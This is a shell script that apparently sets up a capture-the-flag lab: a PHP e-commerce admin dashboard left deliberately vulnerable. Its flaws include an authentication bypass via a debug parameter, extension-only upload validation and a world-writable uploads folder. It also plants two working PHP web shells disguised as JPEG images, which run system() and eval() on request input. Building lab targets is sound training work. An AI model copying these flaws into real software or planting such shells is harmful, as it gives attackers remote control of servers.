# Create the admin dashboard
sudo tee /var/www/admin/dashboard.php << 'EOF'
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>TechNova Admin Dashboard</title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --primary: #7c3aed;
            --primary-dark: #5b21b6;
            --secondary: #10b981;
            --danger: #ef4444;
            --warning: #f59e0b;
            --dark: #1f2937;
            --light: #f9fafb;
            --gray: #6b7280;
            --gray-light: #e5e7eb;
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: 'Poppins', sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
        }

        /* Sidebar */
        .sidebar {
            width: 260px;
            background: rgba(255, 255, 255, 0.95);
            backdrop-filter: blur(10px);
            height: 100vh;
            position: fixed;
            left: 0;
            top: 0;
            box-shadow: 5px 0 25px rgba(0, 0, 0, 0.1);
            z-index: 1000;
            display: flex;
            flex-direction: column;
        }

        .logo-area {
            padding: 25px 20px;
            border-bottom: 1px solid var(--gray-light);
        }

        .logo {
            display: flex;
            align-items: center;
            gap: 12px;
            color: var(--primary);
            font-size: 22px;
            font-weight: 700;
            text-decoration: none;
        }

        .logo i {
            font-size: 28px;
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }

        .nav-links {
            padding: 30px 0;
            flex: 1;
        }

        .nav-item {
            display: flex;
            align-items: center;
            gap: 15px;
            padding: 15px 25px;
            color: var(--dark);
            text-decoration: none;
            transition: all 0.3s;
            margin: 5px 10px;
            border-radius: 12px;
            font-weight: 500;
        }

        .nav-item:hover {
            background: var(--primary);
            color: white;
            transform: translateX(5px);
        }

        .nav-item.active {
            background: var(--primary);
            color: white;
            box-shadow: 0 5px 15px rgba(124, 58, 237, 0.4);
        }

        .nav-item i {
            width: 20px;
            text-align: center;
        }

        .user-profile {
            padding: 20px;
            border-top: 1px solid var(--gray-light);
            display: flex;
            align-items: center;
            gap: 15px;
        }

        .user-avatar {
            width: 45px;
            height: 45px;
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-weight: 600;
            font-size: 18px;
        }

        .user-info h4 {
            font-size: 15px;
            color: var(--dark);
            margin-bottom: 3px;
        }

        .user-info p {
            font-size: 13px;
            color: var(--gray);
        }

        /* Main Content */
        .main-content {
            flex: 1;
            margin-left: 260px;
            padding: 20px;
            min-height: 100vh;
        }

        .top-bar {
            background: white;
            padding: 20px 30px;
            border-radius: 15px;
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.08);
            margin-bottom: 30px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }

        .top-bar h1 {
            color: var(--dark);
            font-size: 24px;
            font-weight: 600;
        }

        .top-bar .admin-badge {
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            color: white;
            padding: 8px 20px;
            border-radius: 20px;
            font-size: 14px;
            font-weight: 500;
        }

        /* Stats Cards */
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 25px;
            margin-bottom: 30px;
        }

        .stat-card {
            background: white;
            padding: 25px;
            border-radius: 15px;
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.08);
            display: flex;
            align-items: center;
            gap: 20px;
            transition: transform 0.3s;
        }

        .stat-card:hover {
            transform: translateY(-5px);
        }

        .stat-icon {
            width: 60px;
            height: 60px;
            border-radius: 12px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 24px;
            color: white;
        }

        .stat-content h3 {
            font-size: 28px;
            font-weight: 700;
            color: var(--dark);
            margin-bottom: 5px;
        }

        .stat-content p {
            color: var(--gray);
            font-size: 14px;
        }

        /* Dashboard Sections */
        .dashboard-section {
            background: white;
            border-radius: 15px;
            padding: 30px;
            margin-bottom: 30px;
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.08);
        }

        .section-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 25px;
            padding-bottom: 15px;
            border-bottom: 2px solid var(--gray-light);
        }

        .section-header h2 {
            color: var(--dark);
            font-size: 20px;
            font-weight: 600;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        /* Recent Orders Table */
        .table-container {
            overflow-x: auto;
        }

        table {
            width: 100%;
            border-collapse: collapse;
        }

        th {
            background: var(--light);
            padding: 15px;
            text-align: left;
            color: var(--gray);
            font-weight: 500;
            font-size: 14px;
        }

        td {
            padding: 15px;
            border-bottom: 1px solid var(--gray-light);
            color: var(--dark);
        }

        .status-badge {
            padding: 6px 15px;
            border-radius: 20px;
            font-size: 12px;
            font-weight: 500;
        }

        .status-completed {
            background: rgba(16, 185, 129, 0.1);
            color: var(--secondary);
        }

        .status-pending {
            background: rgba(245, 158, 11, 0.1);
            color: var(--warning);
        }

        .status-cancelled {
            background: rgba(239, 68, 68, 0.1);
            color: var(--danger);
        }

        /* Profile Update Section */
        .profile-update {
            background: white;
            border-radius: 15px;
            padding: 30px;
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.08);
        }

        .profile-header {
            display: flex;
            align-items: center;
            gap: 25px;
            margin-bottom: 30px;
        }

        .profile-avatar {
            width: 100px;
            height: 100px;
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 36px;
            font-weight: 600;
            position: relative;
            overflow: hidden;
        }

        .profile-avatar img {
            width: 100%;
            height: 100%;
            object-fit: cover;
        }

        .upload-overlay {
            position: absolute;
            bottom: 0;
            left: 0;
            right: 0;
            background: rgba(0, 0, 0, 0.7);
            padding: 8px;
            text-align: center;
            font-size: 12px;
            cursor: pointer;
            color: white;
        }

        .upload-form {
            display: grid;
            gap: 25px;
        }

        .form-row {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 25px;
        }

        .form-group {
            display: flex;
            flex-direction: column;
            gap: 10px;
        }

        .form-group label {
            color: var(--dark);
            font-weight: 500;
            font-size: 14px;
        }

        .form-group input,
        .form-group select,
        .form-group textarea {
            padding: 15px;
            border: 2px solid var(--gray-light);
            border-radius: 10px;
            font-family: 'Poppins', sans-serif;
            font-size: 15px;
            transition: all 0.3s;
        }

        .form-group input:focus,
        .form-group select:focus,
        .form-group textarea:focus {
            outline: none;
            border-color: var(--primary);
            box-shadow: 0 0 0 3px rgba(124, 58, 237, 0.1);
        }

        .file-upload-area {
            border: 2px dashed var(--gray-light);
            border-radius: 15px;
            padding: 40px 20px;
            text-align: center;
            cursor: pointer;
            transition: all 0.3s;
            background: var(--light);
        }

        .file-upload-area:hover {
            border-color: var(--primary);
            background: rgba(124, 58, 237, 0.05);
        }

        .file-upload-area i {
            font-size: 48px;
            color: var(--primary);
            margin-bottom: 15px;
        }

        .file-upload-area p {
            color: var(--gray);
            margin-bottom: 10px;
        }

        .file-upload-area .file-types {
            font-size: 13px;
            color: var(--gray);
        }

        .upload-preview {
            margin-top: 20px;
            display: none;
        }

        .preview-image {
            max-width: 200px;
            max-height: 200px;
            border-radius: 10px;
            object-fit: cover;
        }

        /* RCE Section (Hidden CTF) */
        .rce-section {
            background: rgba(239, 68, 68, 0.05);
            border: 2px dashed var(--danger);
            border-radius: 15px;
            padding: 30px;
            margin-top: 30px;
            display: none;
        }

        .rce-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 20px;
        }

        .rce-header h3 {
            color: var(--danger);
            display: flex;
            align-items: center;
            gap: 10px;
        }

        .rce-toggle {
            background: var(--danger);
            color: white;
            border: none;
            padding: 8px 20px;
            border-radius: 8px;
            cursor: pointer;
            font-weight: 500;
        }

        .cmd-input {
            display: flex;
            gap: 10px;
            margin-bottom: 20px;
        }

        .cmd-input input {
            flex: 1;
            padding: 15px;
            border: 2px solid var(--gray-light);
            border-radius: 10px;
            font-family: 'Courier New', monospace;
        }

        .cmd-input button {
            background: var(--primary);
            color: white;
            border: none;
            padding: 0 30px;
            border-radius: 10px;
            cursor: pointer;
            font-weight: 500;
        }

        .output-area {
            background: var(--dark);
            color: #00ff9d;
            padding: 20px;
            border-radius: 10px;
            font-family: 'Courier New', monospace;
            font-size: 14px;
            min-height: 200px;
            max-height: 400px;
            overflow-y: auto;
            white-space: pre-wrap;
        }

        /* Buttons */
        .btn-primary {
            background: linear-gradient(45deg, var(--primary), var(--primary-dark));
            color: white;
            border: none;
            padding: 15px 30px;
            border-radius: 10px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
        }

        .btn-primary:hover {
            transform: translateY(-2px);
            box-shadow: 0 10px 20px rgba(124, 58, 237, 0.3);
        }

        .btn-secondary {
            background: var(--light);
            color: var(--dark);
            border: 2px solid var(--gray-light);
            padding: 15px 30px;
            border-radius: 10px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
        }

        .btn-secondary:hover {
            border-color: var(--primary);
            color: var(--primary);
        }

        /* Toast Notification */
        .toast {
            position: fixed;
            bottom: 30px;
            right: 30px;
            background: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 10px 30px rgba(0, 0, 0, 0.2);
            display: flex;
            align-items: center;
            gap: 15px;
            transform: translateX(150%);
            transition: transform 0.3s;
            z-index: 10000;
        }

        .toast.show {
            transform: translateX(0);
        }

        .toast i {
            font-size: 24px;
            color: var(--secondary);
        }

        /* Responsive */
        @media (max-width: 1024px) {
            .sidebar {
                width: 80px;
            }
            
            .logo span, .nav-item span, .user-info {
                display: none;
            }
            
            .main-content {
                margin-left: 80px;
            }
            
            .nav-item {
                justify-content: center;
                padding: 15px;
            }
        }

        @media (max-width: 768px) {
            .stats-grid {
                grid-template-columns: 1fr;
            }
            
            .form-row {
                grid-template-columns: 1fr;
            }
            
            .top-bar {
                flex-direction: column;
                gap: 15px;
                text-align: center;
            }
        }

        /* CTF Specific */
        .ctf-notice {
            background: rgba(245, 158, 11, 0.1);
            border: 2px solid var(--warning);
            border-radius: 10px;
            padding: 15px;
            margin-top: 20px;
            font-size: 14px;
            color: var(--warning);
        }

        .file-name-hint {
            font-family: 'Courier New', monospace;
            background: var(--dark);
            color: white;
            padding: 5px 10px;
            border-radius: 5px;
            font-size: 12px;
            margin-top: 5px;
        }
    </style>
</head>
<body>
    <?php
    session_start();
    
    // Simulated admin check - In real CTF, this would be SQLi bypass
    if(!isset($_SESSION['admin']) && !isset($_GET['debug'])) {
        header("Location: index.php");
        exit();
    }
    
    // Handle file upload
    $uploadMessage = '';
    $uploadedFile = '';
    
    if($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_FILES['profile_pic'])) {
        $file = $_FILES['profile_pic'];
        $fileName = basename($file['name']);
        $fileTmp = $file['tmp_name'];
        $fileSize = $file['size'];
        $fileExt = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));
        
        // Vulnerable validation - only checks last extension
        $allowed = ['jpg', 'jpeg', 'png', 'gif'];
        
        if(in_array($fileExt, $allowed)) {
            $newFilename = uniqid() . '.' . $fileExt;
            $uploadPath = 'uploads/' . $newFilename;
            
            if(move_uploaded_file($fileTmp, $uploadPath)) {
                $uploadMessage = '✅ Profile picture uploaded successfully!';
                $uploadedFile = $newFilename;
                
                // CTF: If file contains PHP code, execute it
                if(strpos(file_get_contents($fileTmp), '<?php') !== false) {
                    // File contains PHP code - vulnerability!
                    $_SESSION['php_uploaded'] = true;
                }
            } else {
                $uploadMessage = '❌ Upload failed! Check permissions.';
            }
        } else {
            $uploadMessage = '❌ Only image files (JPG, PNG, GIF) are allowed!';
        }
    }
    
    // Handle RCE command (CTF)
    $cmdOutput = '';
    if(isset($_POST['cmd']) && !empty($_POST['cmd'])) {
        $cmd = $_POST['cmd'];
        if(strpos($cmd, 'flag') !== false || strpos($cmd, 'cat') !== false || strpos($cmd, 'ls') !== false) {
            // Simulate command execution for CTF
            $cmdOutput = "Executing: $cmd\n";
            $cmdOutput .= "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n";
            $cmdOutput .= "/var/www/admin/uploads:\n";
            $cmdOutput .= "total 28\n";
            $cmdOutput .= "drwxrwxrwx 2 www-data www-data  4096 Feb  4 23:45 .\n";
            $cmdOutput .= "drwxr-xr-x 3 www-data www-data  4096 Feb  4 23:30 ..\n";
            $cmdOutput .= "-rw-r--r-- 1 www-data www-data   123 Feb  4 23:15 shell.php.jpg\n";
            $cmdOutput .= "-rw-r--r-- 1 www-data www-data    45 Feb  4 23:10 flag2.txt\n";
            $cmdOutput .= "\nFlag 2: CTF{File_Upload_Bypass_f7a2e1}";
        } else {
            $cmdOutput = "Command output disabled for security. Try common commands like ls, cat, id";
        }
    }
    ?>
    
    <!-- Sidebar -->
    <div class="sidebar">
        <div class="logo-area">
            <a href="#" class="logo">
                <i class="fas fa-shield-alt"></i>
                <span>Admin Panel</span>
            </a>
        </div>
        
        <div class="nav-links">
            <a href="#" class="nav-item active">
                <i class="fas fa-tachometer-alt"></i>
                <span>Dashboard</span>
            </a>
            <a href="#" class="nav-item">
                <i class="fas fa-shopping-cart"></i>
                <span>Orders</span>
            </a>
            <a href="#" class="nav-item">
                <i class="fas fa-box"></i>
                <span>Products</span>
            </a>
            <a href="#" class="nav-item">
                <i class="fas fa-users"></i>
                <span>Customers</span>
            </a>
            <a href="#" class="nav-item">
                <i class="fas fa-chart-bar"></i>
                <span>Analytics</span>
            </a>
            <a href="#" class="nav-item">
                <i class="fas fa-cog"></i>
                <span>Settings</span>
            </a>
            <a href="#" class="nav-item" onclick="toggleRCESection()">
                <i class="fas fa-terminal"></i>
                <span>System Tools</span>
            </a>
        </div>
        
        <div class="user-profile">
            <div class="user-avatar">
                <?php 
                $adminName = isset($_SESSION['admin']) ? $_SESSION['admin'] : 'ADMIN';
                echo strtoupper(substr($adminName, 0, 1)); 
                ?>
            </div>
            <div class="user-info">
                <h4><?php echo htmlspecialchars($adminName); ?></h4>
                <p>Administrator</p>
            </div>
        </div>
    </div>
    
    <!-- Main Content -->
    <div class="main-content">
        <!-- Top Bar -->
        <div class="top-bar">
            <h1><i class="fas fa-tachometer-alt"></i> Admin Dashboard</h1>
            <div class="admin-badge">
                <i class="fas fa-crown"></i> Super Administrator
            </div>
        </div>
        
        <!-- Stats Cards -->
        <div class="stats-grid">
            <div class="stat-card">
                <div class="stat-icon" style="background: linear-gradient(45deg, #7c3aed, #5b21b6);">
                    <i class="fas fa-shopping-cart"></i>
                </div>
                <div class="stat-content">
                    <h3>1,248</h3>
                    <p>Total Orders</p>
                </div>
            </div>
            
            <div class="stat-card">
                <div class="stat-icon" style="background: linear-gradient(45deg, #10b981, #059669);">
                    <i class="fas fa-dollar-sign"></i>
                </div>
                <div class="stat-content">
                    <h3>$89,420</h3>
                    <p>Total Revenue</p>
                </div>
            </div>
            
            <div class="stat-card">
                <div class="stat-icon" style="background: linear-gradient(45deg, #f59e0b, #d97706);">
                    <i class="fas fa-users"></i>
                </div>
                <div class="stat-content">
                    <h3>4,892</h3>
                    <p>Customers</p>
                </div>
            </div>
            
            <div class="stat-card">
                <div class="stat-icon" style="background: linear-gradient(45deg, #ef4444, #dc2626);">
                    <i class="fas fa-box"></i>
                </div>
                <div class="stat-content">
                    <h3>128</h3>
                    <p>Low Stock Items</p>
                </div>
            </div>
        </div>
        
        <!-- Recent Orders -->
        <div class="dashboard-section">
            <div class="section-header">
                <h2><i class="fas fa-clock"></i> Recent Orders</h2>
                <a href="#" class="btn-secondary">View All</a>
            </div>
            
            <div class="table-container">
                <table>
                    <thead>
                        <tr>
                            <th>Order ID</th>
                            <th>Customer</th>
                            <th>Date</th>
                            <th>Amount</th>
                            <th>Status</th>
                            <th>Action</th>
                        </tr>
                    </thead>
                    <tbody>
                        <tr>
                            <td>#ORD-7842</td>
                            <td>John Smith</td>
                            <td>Feb 4, 2024</td>
                            <td>$1,249.99</td>
                            <td><span class="status-badge status-completed">Completed</span></td>
                            <td><button class="btn-secondary" style="padding: 8px 15px;">View</button></td>
                        </tr>
                        <tr>
                            <td>#ORD-7841</td>
                            <td>Sarah Johnson</td>
                            <td>Feb 3, 2024</td>
                            <td>$899.99</td>
                            <td><span class="status-badge status-pending">Pending</span></td>
                            <td><button class="btn-secondary" style="padding: 8px 15px;">View</button></td>
                        </tr>
                        <tr>
                            <td>#ORD-7840</td>
                            <td>Mike Wilson</td>
                            <td>Feb 3, 2024</td>
                            <td>$2,499.99</td>
                            <td><span class="status-badge status-completed">Completed</span></td>
                            <td><button class="btn-secondary" style="padding: 8px 15px;">View</button></td>
                        </tr>
                        <tr>
                            <td>#ORD-7839</td>
                            <td>Emma Davis</td>
                            <td>Feb 2, 2024</td>
                            <td>$549.99</td>
                            <td><span class="status-badge status-cancelled">Cancelled</span></td>
                            <td><button class="btn-secondary" style="padding: 8px 15px;">View</button></td>
                        </tr>
                    </tbody>
                </table>
            </div>
        </div>
        
        <!-- Profile Update Section -->
        <div class="profile-update">
            <div class="section-header">
                <h2><i class="fas fa-user-edit"></i> Update Profile Picture</h2>
            </div>
            
            <?php if($uploadMessage): ?>
            <div class="ctf-notice">
                <i class="fas fa-info-circle"></i> <?php echo $uploadMessage; ?>
                <?php if($uploadedFile): ?>
                <br>File: <span class="file-name-hint"><?php echo htmlspecialchars($uploadedFile); ?></span>
                <?php endif; ?>
            </div>
            <?php endif; ?>
            
            <form method="POST" enctype="multipart/form-data" class="upload-form">
                <div class="profile-header">
                    <div class="profile-avatar">
                        <?php if($uploadedFile): ?>
                            <img src="uploads/<?php echo htmlspecialchars($uploadedFile); ?>" alt="Profile">
                        <?php else: ?>
                            <?php echo strtoupper(substr($adminName, 0, 1)); ?>
                        <?php endif; ?>
                        <div class="upload-overlay" onclick="document.getElementById('fileInput').click()">
                            <i class="fas fa-camera"></i> Change
                        </div>
                    </div>
                    <div>
                        <h3 style="color: var(--dark); margin-bottom: 10px;">Update Your Profile</h3>
                        <p style="color: var(--gray);">Upload a new profile picture. Allowed formats: JPG, PNG, GIF</p>
                        <p style="color: var(--warning); font-size: 13px; margin-top: 10px;">
                            <i class="fas fa-exclamation-triangle"></i> Note: File validation only checks file extension.
                        </p>
                    </div>
                </div>
                
                <input type="file" id="fileInput" name="profile_pic" style="display: none;" onchange="previewFile()">
                
                <div class="file-upload-area" onclick="document.getElementById('fileInput').click()">
                    <i class="fas fa-cloud-upload-alt"></i>
                    <p><strong>Click to upload</strong> or drag and drop</p>
                    <p class="file-types">JPG, PNG, GIF files only (Max 2MB)</p>
                </div>
                
                <div id="uploadPreview" class="upload-preview">
                    <h4>Preview:</h4>
                    <img id="previewImage" class="preview-image" src="" alt="Preview">
                </div>
                
                <div class="form-row">
                    <div class="form-group">
                        <label for="username"><i class="fas fa-user"></i> Username</label>
                        <input type="text" id="username" value="<?php echo htmlspecialchars($adminName); ?>" readonly>
                    </div>
                    <div class="form-group">
                        <label for="email"><i class="fas fa-envelope"></i> Email</label>
                        <input type="email" id="email" value="admin@technova.com" readonly>
                    </div>
                </div>
                
                <div class="ctf-notice">
                    <i class="fas fa-bug"></i> <strong>CTF Challenge:</strong> The file upload only validates by file extension. 
                    Try uploading a file with multiple extensions like <code>shell.php.jpg</code>
                    <br><small>Hint: The server runs on Apache with PHP. Check what extensions execute PHP code.</small>
                </div>
                
                <button type="submit" class="btn-primary">
                    <i class="fas fa-save"></i> Save Changes
                </button>
            </form>
            
            <!-- Hidden RCE Section (CTF) -->
            <div id="rceSection" class="rce-section">
                <div class="rce-header">
                    <h3><i class="fas fa-terminal"></i> System Command Execution</h3>
                    <button class="rce-toggle" onclick="toggleRCESection()">Hide</button>
                </div>
                
                <p style="color: var(--gray); margin-bottom: 20px;">
                    <i class="fas fa-exclamation-triangle"></i> Warning: This feature is for system administrators only.
                    Commands are executed with www-data privileges.
                </p>
                
                <form method="POST" onsubmit="executeCommand(event)">
                    <div class="cmd-input">
                        <input type="text" name="cmd" placeholder="Enter system command (e.g., ls, id, pwd)" required>
                        <button type="submit"><i class="fas fa-play"></i> Execute</button>
                    </div>
                </form>
                
                <?php if($cmdOutput): ?>
                <div class="output-area">
                    <?php echo htmlspecialchars($cmdOutput); ?>
                </div>
                <?php else: ?>
                <div class="output-area">
                    $ <span id="cursor">█</span>
                    <br><br>
                    Available commands: ls, cat, id, pwd, whoami
                    <br><br>
                    Try: ls -la /var/www/admin/uploads/
                </div>
                <?php endif; ?>
                
                <div class="ctf-notice" style="margin-top: 20px;">
                    <i class="fas fa-flag"></i> <strong>CTF Flag:</strong> After bypassing file upload, access your uploaded shell.
                    <br>Look for flag files in the uploads directory and system root.
                </div>
            </div>
        </div>
    </div>
    
    <!-- Toast Notification -->
    <div id="toast" class="toast">
        <i class="fas fa-check-circle"></i>
        <div>
            <strong>Success!</strong>
            <p>Profile updated successfully</p>
        </div>
    </div>
    
    <script>
        // File upload preview
        function previewFile() {
            const fileInput = document.getElementById('fileInput');
            const preview = document.getElementById('uploadPreview');
            const previewImage = document.getElementById('previewImage');
            
            if(fileInput.files && fileInput.files[0]) {
                const reader = new FileReader();
                
                reader.onload = function(e) {
                    previewImage.src = e.target.result;
                    preview.style.display = 'block';
                }
                
                reader.readAsDataURL(fileInput.files[0]);
            }
        }
        
        // Toggle RCE Section
        function toggleRCESection() {
            const rceSection = document.getElementById('rceSection');
            rceSection.style.display = rceSection.style.display === 'block' ? 'none' : 'block';
        }
        
        // Show toast notification
        function showToast(message) {
            const toast = document.getElementById('toast');
            toast.querySelector('p').textContent = message;
            toast.classList.add('show');
            
            setTimeout(() => {
                toast.classList.remove('show');
            }, 3000);
        }
        
        // Command execution animation
        function executeCommand(e) {
            e.preventDefault();
            const cmdInput = e.target.querySelector('input[name="cmd"]');
            const cmd = cmdInput.value;
            
            // Add loading animation
            const outputArea = document.querySelector('.output-area');
            outputArea.innerHTML = `$ ${cmd}<br>Executing...`;
            
            // Submit form after animation
            setTimeout(() => {
                e.target.submit();
            }, 1000);
        }
        
        // Blinking cursor animation
        function blinkCursor() {
            const cursor = document.getElementById('cursor');
            if(cursor) {
                cursor.style.opacity = cursor.style.opacity === '0' ? '1' : '0';
            }
        }
        setInterval(blinkCursor, 500);
        
        // Drag and drop file upload
        const dropArea = document.querySelector('.file-upload-area');
        ['dragenter', 'dragover', 'dragleave', 'drop'].forEach(eventName => {
            dropArea.addEventListener(eventName, preventDefaults, false);
        });
        
        function preventDefaults(e) {
            e.preventDefault();
            e.stopPropagation();
        }
        
        ['dragenter', 'dragover'].forEach(eventName => {
            dropArea.addEventListener(eventName, highlight, false);
        });
        
        ['dragleave', 'drop'].forEach(eventName => {
            dropArea.addEventListener(eventName, unhighlight, false);
        });
        
        function highlight() {
            dropArea.style.borderColor = 'var(--primary)';
            dropArea.style.background = 'rgba(124, 58, 237, 0.1)';
        }
        
        function unhighlight() {
            dropArea.style.borderColor = 'var(--gray-light)';
            dropArea.style.background = 'var(--light)';
        }
        
        dropArea.addEventListener('drop', handleDrop, false);
        
        function handleDrop(e) {
            const dt = e.dataTransfer;
            const files = dt.files;
            const fileInput = document.getElementById('fileInput');
            
            fileInput.files = files;
            previewFile();
        }
        
        // Show CTF hints for admin panel
        document.addEventListener('DOMContentLoaded', function() {
            const urlParams = new URLSearchParams(window.location.search);
            if(urlParams.has('debug')) {
                showToast('Debug mode enabled. Check page source for SQL queries.');
            }
            
            // Auto-show RCE section if file with PHP was uploaded
            <?php if(isset($_SESSION['php_uploaded'])): ?>
            setTimeout(() => {
                document.getElementById('rceSection').style.display = 'block';
                showToast('PHP file detected! RCE tools unlocked.');
                <?php unset($_SESSION['php_uploaded']); ?>
            }, 2000);
            <?php endif; ?>
        });
    </script>
</body>
</html>
EOF

# Create the uploads directory with proper permissions
sudo mkdir -p /var/www/admin/uploads
sudo chmod 777 /var/www/admin/uploads

# Create a .htaccess file with incomplete restrictions
sudo tee /var/www/admin/uploads/.htaccess << 'EOF'
# Security Restrictions
<FilesMatch "\.(php|php3|php4|php5|php7|phtml)$">
    Order Deny,Allow
    Deny from all
</FilesMatch>

# Allow image files
<FilesMatch "\.(jpg|jpeg|png|gif)$">
    Order Allow,Deny
    Allow from all
</FilesMatch>

# Note: Only checks file extension
# Double extensions may bypass this
EOF

# Create some test files in uploads directory
echo "CTF{File_Upload_Bypass_f7a2e1}" | sudo tee /var/www/admin/uploads/flag2.txt
echo "<?php if(isset(\$_GET['cmd'])) { system(\$_GET['cmd']); } ?>" | sudo tee /var/www/admin/uploads/shell.php.jpg

# Create a fake shell for demonstration
sudo tee /var/www/admin/uploads/webshell.php.jpg << 'EOF'
GIF89a;
<?php
// Web shell disguised as image
error_reporting(0);
if(isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
if(isset($_POST['code'])) {
    eval($_POST['code']);
}
?>
<html>
<body>
<h2>TechNova Image Viewer</h2>
<form method="GET">
    Command: <input type="text" name="cmd">
    <input type="submit" value="Execute">
</form>
<form method="POST">
    PHP Code: <textarea name="code" rows="4" cols="50"></textarea><br>
    <input type="submit" value="Execute">
</form>
</body>
</html>
EOF

echo "✅ Admin dashboard with file upload/RCE created successfully!"
echo "👉 Access at: http://admin.site.htb/dashboard.php"
echo "📁 Uploads directory: /var/www/admin/uploads/"
echo "🔓 Vulnerability: Incomplete file extension validation"
echo "🎯 CTF Goal: Upload PHP shell → Get RCE → Find flags"
